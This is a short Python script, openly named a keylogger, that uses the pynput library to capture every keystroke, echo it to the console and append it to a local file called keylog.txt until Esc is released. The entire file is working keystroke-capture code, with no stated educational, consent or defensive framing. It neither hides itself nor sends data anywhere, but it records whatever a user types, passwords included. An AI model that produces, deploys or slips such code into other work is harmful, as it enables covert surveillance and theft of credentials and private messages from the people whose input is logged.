from pynput import keyboard

log_file = "keylog.txt"


def on_press(key):
    try:
        log = f"{key.char}"
    except AttributeError:
        log = f"[{key}]"

    print(log, end="")

    with open (log_file, "a") as f:
        f.write(log)

def on_release(key):
    if key == keyboard.Key.esc:
        print("keylogger_stopped")
        return False
print("Keylogger started...Press Ctrl+C to stop...")

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()